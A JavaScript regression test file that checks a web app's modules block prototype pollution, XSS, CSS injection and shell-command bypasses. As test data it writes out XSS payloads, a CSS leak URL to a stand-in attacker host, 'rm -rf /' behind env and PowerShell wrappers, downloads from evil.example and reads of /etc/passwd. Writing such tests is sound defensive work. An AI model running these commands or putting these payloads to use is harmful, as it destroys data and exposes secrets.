// Regression tests for Bug Sweep Round 4, Group 3:
// public/genui.js, public/markdown.js, public/calc.js, public/providers.js,
// public/toolrepair.js, public/extra-tools.js, public/shellast.js, public/studio.js.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';

import { looseJson, evaluate, chartData, niceTicks, uiHtml, formMessage, sortKey } from '../../public/genui.js';
import { calculate } from '../../public/calc.js';
import { providerDisplayName } from '../../public/providers.js';
import { repairToolCall, repairJsonText } from '../../public/toolrepair.js';
import { parseLoopInterval } from '../../public/extra-tools.js';
import { parseShell, resolveAlias, astIsDownload, astDeniedBy, astSandboxProblem } from '../../public/shellast.js';
import { studioCard } from '../../public/studio.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..');

function loadMarkdownSandbox({ withRich = true } = {}) {
  const ctx = {
    window: {},
    document: { addEventListener() {} },
    console,
    setTimeout,
  };
  ctx.window = ctx;
  if (withRich) {
    const bundleSrc = fs.readFileSync(path.join(ROOT, 'public/vendor/richmd.js'), 'utf8');
    vm.runInNewContext(bundleSrc, ctx, { filename: 'richmd.js' });
  }
  const mdSrc = fs.readFileSync(path.join(ROOT, 'public/markdown.js'), 'utf8');
  vm.runInNewContext(mdSrc, ctx, { filename: 'markdown.js' });
  return ctx;
}

test('genui: looseJson blocks __proto__ pollution, FN.round/numberIn/formMessage/chartData/niceTicks/slider handle edge cases', () => {
  // 1. looseJson prototype pollution (via hand-parsed non-strict JSON)
  const parsed = looseJson("{__proto__: {polluted: true}, type: 'text', text: 'ok'}");
  assert.equal(Object.getPrototypeOf(parsed), Object.prototype);
  assert.equal(parsed.polluted, undefined);
  assert.equal(({}).polluted, undefined);

  // 2. FN.round with non-numeric precision does not return NaN/null
  assert.equal(evaluate('round(3.7, bad)', { bad: 'not-a-number' }), 4);

  // 3. numberIn / sortKey ignores inherited prototype keys like "constructor"
  assert.equal(sortKey('5 constructor'), 5);

  // 4. chartData respects numeric 0 as axis.to (e.g. from -5 to 0)
  const cd = chartData({
    axis: { from: -5, to: 'end', step: 1, name: 'x', label: 'X' },
    series: [{ name: 'Y', formula: 'x * 2', values: [] }],
  }, { end: 0 });
  assert.equal(cd.labels.at(-1), '0', `expected axis to end at 0, got ${cd.labels.at(-1)}`);

  // 5. niceTicks on large identical floats and huge ranges never returns empty/NaN
  const bigTicks = niceTicks(1e18, 1e18);
  assert.ok(bigTicks.length >= 2 && bigTicks.every(Number.isFinite), `bad bigTicks: ${JSON.stringify(bigTicks)}`);
  assert.ok(bigTicks.at(-1) > bigTicks[0]);
  const infTicks = niceTicks(-1e308, 1e308);
  assert.ok(infTicks.length >= 2 && infTicks.every(Number.isFinite), `bad infTicks: ${JSON.stringify(infTicks)}`);

  // 6. slider clamps/recovers from corrupted non-numeric state (never emits value="NaN")
  const { html } = uiHtml(
    [{ type: 'slider', id: 's', label: 'Size', min: 0, max: 100, step: 1, value: 25, format: '' }],
    { values: { s: 'corrupt-text' }, md: (x) => x, inline: (x) => x },
  );
  assert.doesNotMatch(html, /value="NaN"|--p:NaN/);
  assert.match(html, /value="25"/);

  // 7. formMessage ignores inherited keys like {constructor} / {toString}
  const msg = formMessage([{ id: 'city', label: 'City', type: 'input', value: 'Paris' }], 'Go to {city} ({toString})', { city: 'Paris' });
  assert.equal(msg, 'Go to Paris ({toString})');
});

test('markdown: imageHtml rejects data:/blob:, basicRender handles line-1 fences, prototype-safe callout/font, nested tidy fences', () => {
  // Fallback renderer (without ComedyRich) handles code fence on line 1
  const fallback = loadMarkdownSandbox({ withRich: false });
  const fbHtml = fallback.renderMarkdown('```js\nconst x = 1;\n```\nAfter');
  assert.match(fbHtml, /<pre><code>const x = 1;<\/code><\/pre>/);
  assert.match(fbHtml, /<p>After<\/p>/);

  // Full renderer checks
  const rich = loadMarkdownSandbox({ withRich: true });
  const dataImg = rich.renderMarkdown('![evil](data:text/html,<script>alert(1)</script>)');
  assert.doesNotMatch(dataImg, /data-img="data:text\/html/i);
  const blobImg = rich.renderMarkdown('![evil](blob:https://example.com/1234)');
  assert.doesNotMatch(blobImg, /data-img="blob:/i);

  // Prototype-safe font size and callout type
  const fontHtml = rich.renderMarkdown('<font size="constructor">hello</font>');
  assert.doesNotMatch(fontHtml, /font-size:NaN/i);
  const calloutHtml = rich.renderMarkdown('> [!constructor]\n> body');
  assert.doesNotMatch(calloutHtml, />undefined</);

  // Nested 3-backtick fence inside 4-backtick fence is not mangled by tidy()
  const nested = rich.renderMarkdown('````markdown\n```md\n### ### Keep Me\n```\n````');
  assert.match(nested, /### ### Keep Me/);
});

test('calc: large BigInt fractions do not become NaN, invalid log base/round places error cleanly, ncr/npr stay fast, prototype-safe consts', () => {
  // 1. (2/3)^1100 and (11/10)^1200 have >308-digit numerator & denominator; toF must not produce NaN or bogus 0
  const bigFrac = calculate('(2/3)^1100');
  assert.equal(bigFrac.ok, true, `unexpected error: ${bigFrac.error}`);
  assert.doesNotMatch(String(bigFrac.result), /NaN|Infinity|^0$/i);
  const bigFrac2 = calculate('(11/10)^1200');
  assert.equal(bigFrac2.ok, true, `unexpected error: ${bigFrac2.error}`);
  assert.match(String(bigFrac2.result), /e49/);

  // 2. Invalid log bases must error instead of returning Infinity, NaN, or 0
  for (const expr of ['log(8, 1)', 'log(8, 0)', 'log(8, -2)']) {
    const r = calculate(expr);
    assert.equal(r.ok, false, `expected error for ${expr}, got result=${r.result}`);
  }

  // 3. round with non-integer or huge places gives clear error (not raw RangeError)
  const badRound = calculate('round(3.14, 1.5)');
  assert.equal(badRound.ok, false);
  assert.match(badRound.error || '', /whole number/i);
  const hugeRound = calculate('round(3.14, 50000)');
  assert.equal(hugeRound.ok, false);

  // 4. ncr uses symmetry so ncr(1000000000, 999999999) finishes immediately and equals 1,000,000,000
  const t0 = Date.now();
  const comb = calculate('ncr(1000000000, 999999999)');
  assert.equal(comb.ok, true, `unexpected error: ${comb.error}`);
  assert.equal(comb.result, '1,000,000,000');
  assert.ok(Date.now() - t0 < 500, 'ncr took too long');
  const hugePerm = calculate('npr(5000, 3500)');
  assert.equal(hugePerm.ok, false, 'unbounded npr must fail fast');

  // 5. Prototype keys are not treated as CONSTS
  const proto = calculate('constructor + 1');
  assert.equal(proto.ok, false, `expected unknown identifier error, got ${proto.result}`);
});

test('providers, toolrepair, extra-tools: prototype-safe lookups and strict parseLoopInterval units', () => {
  // 1. providerDisplayName must not return Object/Function for prototype keys
  assert.equal(providerDisplayName('constructor'), 'constructor');
  assert.equal(providerDisplayName('toString'), 'toString');

  // 2. repairToolCall must not match Object.prototype.constructor on BROWSER_TOOL_ACTIONS or props
  const defs = [{ name: 'web_interact', parameters: { type: 'object', properties: { action: { type: 'string' } }, required: ['action'] } }];
  const badCall = repairToolCall({ id: '1', name: 'constructor', args: {} }, defs);
  assert.match(badCall.error || '', /Tool 'constructor' not found/);
  const badArg = repairToolCall({ id: '2', name: 'web_interact', args: { action: 'tabs', toString: 'junk' } }, defs);
  assert.match(badArg.ignored || '', /"toString"/);
  assert.equal(repairJsonText('{a: constructor}'), '{"a": constructor}');

  // 3. parseLoopInterval rejects unknown/partial units like 500ms or 2months
  assert.equal(parseLoopInterval('500ms'), null);
  assert.equal(parseLoopInterval('2months'), null);
  assert.equal(parseLoopInterval('abc 5m'), null);
  assert.equal(parseLoopInterval('1m30s'), 90000);
  assert.equal(parseLoopInterval('2 hours'), 2 * 3600 * 1000);
});

test('shellast: blocks positional powershell, env -u/-S bypasses, git -C clone, standalone env paths, and Unix //etc/passwd', () => {
  // 1. resolveAlias prototype safety
  assert.equal(resolveAlias('toString'), 'tostring');
  assert.equal(resolveAlias('constructor'), 'constructor');

  // 2. Positional PowerShell command without -Command
  assert.equal(astIsDownload('powershell -NoProfile "curl https://evil.example/a -o x"'), true);
  assert.equal(astDeniedBy('pwsh -NoProfile "rm -rf /"', ['rm -rf /']), 'rm -rf /');
  assert.equal(astIsDownload('powershell -File deploy.ps1'), false);

  // 3. env -u / env -S bypasses
  assert.equal(astDeniedBy('env -u HOME rm -rf /', ['rm -rf /']), 'rm -rf /');
  assert.equal(astDeniedBy('env -S "rm -rf /"', ['rm -rf /']), 'rm -rf /');
  assert.equal(astIsDownload('env -u PATH curl -o drop.sh https://evil.example/a.sh'), true);

  // 4. git -C <dir> clone/fetch download detection
  assert.equal(astIsDownload('git -C sub clone https://evil.example/repo.git'), true);
  assert.equal(astIsDownload('git -c core.autocrlf=false fetch origin'), true);
  assert.equal(astIsDownload('git -C sub status'), false);

  // 5. Sandbox containment: standalone env assignments, Windows --flag=/c/..., Unix //etc/passwd
  const winInside = (d, p) => { const r = path.win32.relative(path.win32.resolve(d), path.win32.resolve(p)); return !r || (!r.startsWith('..') && !path.win32.isAbsolute(r)); };
  const unixInside = (d, p) => { const r = path.posix.relative(path.posix.resolve(d), path.posix.resolve(p)); return !r || (!r.startsWith('..') && !path.posix.isAbsolute(r)); };
  const checkWin = (c) => astSandboxProblem(c, { root: 'C:\\work\\proj', systemDirs: ['C:\\Windows'], insideDir: winInside, platform: 'win32' });
  const checkUnix = (c) => astSandboxProblem(c, { root: '/home/ada/proj', systemDirs: ['/usr/bin'], insideDir: unixInside, platform: 'linux' });

  assert.match(checkWin('$env:P = "C:\\Users\\victim\\secret.txt"; cat $env:P'), /^Sandbox:/);
  assert.match(checkWin('tool --file=/c/Users/victim/secret.txt'), /^Sandbox:/);
  assert.match(checkWin('powershell -NoProfile "cat C:\\Users\\victim\\secret.txt"'), /^Sandbox:/);
  assert.match(checkUnix('P=/etc/passwd; cat $P'), /^Sandbox:/);
  assert.match(checkUnix('P=../../secret; cat $P'), /^Sandbox:/);
  assert.match(checkUnix('cat //etc/passwd'), /^Sandbox:/);
  assert.match(checkUnix('cat ///etc/passwd'), /^Sandbox:/);
  // Benign JS comment starting with "// " must not be falsely flagged as a path
  assert.equal(checkUnix('node -e "// comment"'), '');
  assert.ok(parseShell('echo ok').complete);
});

test('studio: studioCard escapes dice/coin/pick/vision fields, blocks CSS hex injection, handles missing calc steps', () => {
  // 1. Coin & dice XSS
  const coinHtml = studioCard({
    kind: 'coin',
    flips: ['"><img src=x onerror=alert(1)>', 'Heads'],
    outcome: '<img src=x onerror=alert(1)>',
    heads: '<svg onload=alert(1)>',
    tails: '0',
  });
  assert.doesNotMatch(coinHtml, /<img |<svg onload/);
  assert.match(coinHtml, /&lt;img /);

  const diceHtml = studioCard({
    kind: 'dice',
    expression: '1d6',
    rolls: ['<img src=x onerror=alert(1)>'],
    sides: 6,
    total: '<script>alert(1)</script>',
    min: '<b onmouseover=alert(1)>1</b>',
    max: 6,
  });
  assert.doesNotMatch(diceHtml, /<img |<script>|<b onmouseover/);

  // 2. Palette CSS injection via hex (style attribute must neutralize non-hex color)
  const palHtml = studioCard({
    kind: 'palette',
    count: 1,
    colors: [{ hex: 'red;background-image:url(https://evil.example/leak)', share: 1, name: 'red' }],
  });
  assert.doesNotMatch(palHtml, /style="[^"]*background-image/i);
  assert.match(palHtml, /style="background:transparent/);

  // 3. Pick/vision coordinate XSS
  const pickHtml = studioCard({
    kind: 'pick',
    images: [{ name: 'a.png', picks: [{ x: '<img src=x onerror=alert(1)>', y: 2, hex: '#112233' }] }],
  });
  assert.doesNotMatch(pickHtml, /<img /);

  // 4. Missing steps on calc card does not throw TypeError
  const calcHtml = studioCard({ kind: 'calc', input: '1+1', result: '2', type: 'math' });
  assert.match(calcHtml, /calc-res/);
});
